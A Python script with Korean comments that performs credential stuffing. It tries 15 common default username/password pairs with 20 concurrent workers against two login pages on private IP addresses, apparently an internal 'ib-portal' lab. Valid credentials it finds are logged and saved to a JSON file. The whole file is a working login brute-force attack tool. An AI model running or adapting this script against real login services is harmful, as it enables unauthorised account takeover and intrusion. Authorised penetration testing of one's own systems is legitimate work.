#!/usr/bin/env python3
"""
Credential 스킬 v5.1 - 사설 IP 전용 Credential Stuffing
로그: cred_skill_attack.log
"""
import sys
import os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from stuffer import ConcurrentWebTester
from datetime import datetime
import json

# 사설 IP 타겟들
INTERNAL_TARGETS = [
    ('front', 'http://192.168.48.2:8000/login', 'ib-portal front network'),
    ('auth', 'http://192.168.32.3:8000/login', 'ib-portal auth network'),
]

CREDENTIALS = [
    ("admin", "admin123"), ("admin", "password"), ("admin", "admin"),
    ("customer", "customer123"), ("customer", "1234"), ("customer", "123456"),
    ("test", "test123"), ("user", "user123"),
    ("finlab", "finlab123"), ("finlab", "finlab"),
    ("root", "root"), ("guest", "guest"),
    ("bank", "bank123"), ("manager", "manager123"), ("operator", "operator123"),
]

LOG_FILE = 'cred_skill_attack.log'

def log(msg=""):
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    line = f"[{timestamp}] {msg}"
    print(line)
    with open(LOG_FILE, 'a', encoding='utf-8') as f:
        f.write(line + '\n')

def run_attack():
    # 로그 초기화
    with open(LOG_FILE, 'w', encoding='utf-8') as f:
        f.write("="*70 + "\n")
        f.write("Credential 스킬 v5.1 - 사설 IP Credential Stuffing Attack\n")
        f.write(f"Start Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write("="*70 + "\n\n")
    
    log("="*70)
    log("Credential 스킬 v5.1 - 사설 IP Credential Stuffing")
    log("="*70)
    log(f"타겟: {len(INTERNAL_TARGETS)} 개")
    log(f"Credential: {len(CREDENTIALS)} 개")
    log(f"Workers: 20")
    log()
    
    all_results = []
    tester = ConcurrentWebTester(workers=20, timeout=5, verbose=True)
    
    for net_name, target, description in INTERNAL_TARGETS:
        log("-"*70)
        log(f"🎯 {net_name.upper()} 네트워크: {target}")
        log(f"   설명: {description}")
        log("-"*70)
        
        start_time = datetime.now()
        
        # 테스트 실행
        results, attempts = tester.test_many(
            url=target,
            credentials=CREDENTIALS,
            username_field='user',
            password_field='password',
            success_indicators=['redirecting', 'dashboard', 'welcome', 'token', 'authenticated', 'success'],
            failure_indicators=['incorrect', 'invalid', 'wrong', 'failed', 'error']
        )
        
        elapsed = (datetime.now() - start_time).total_seconds()
        
        log(f"\n📊 {net_name} 결과:")
        log(f"   시도: {attempts}")
        log(f"   성공: {len(results)}")
        log(f"   소요시간: {elapsed:.2f}s")
        log(f"   속도: {attempts/elapsed:.1f} creds/sec")
        
        for result in results:
            log(f"   ✅ {result['username']}:{result['password']} - {result['message']}")
        
        all_results.extend([{
            'network': net_name,
            'target': target,
            'description': description,
            **r
        } for r in results])
        
        log()
    
    # 최종 요약
    log("="*70)
    log("📈 최종 결과")
    log("="*70)
    log(f"총 시도: {len(CREDENTIALS) * len(INTERNAL_TARGETS)}")
    log(f"총 성공: {len(all_results)}")
    log(f"완료 시간: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    log("="*70)
    
    # JSON 결과 저장
    output = {
        'method': 'Credential 스킬 v5.1',
        'target_type': '사설 IP (Internal Networks)',
        'timestamp': datetime.now().isoformat(),
        'targets': [(n, t, d) for n, t, d in INTERNAL_TARGETS],
        'total_attempts': len(CREDENTIALS) * len(INTERNAL_TARGETS),
        'successful': len(all_results),
        'results': all_results
    }
    
    with open('cred_skill_attack_results.json', 'w', encoding='utf-8') as f:
        json.dump(output, f, indent=2, ensure_ascii=False)
    
    log(f"\n💾 결과 저장:")
    log(f"   - cred_skill_attack.log")
    log(f"   - cred_skill_attack_results.json")
    
    return output

if __name__ == '__main__':
    run_attack()
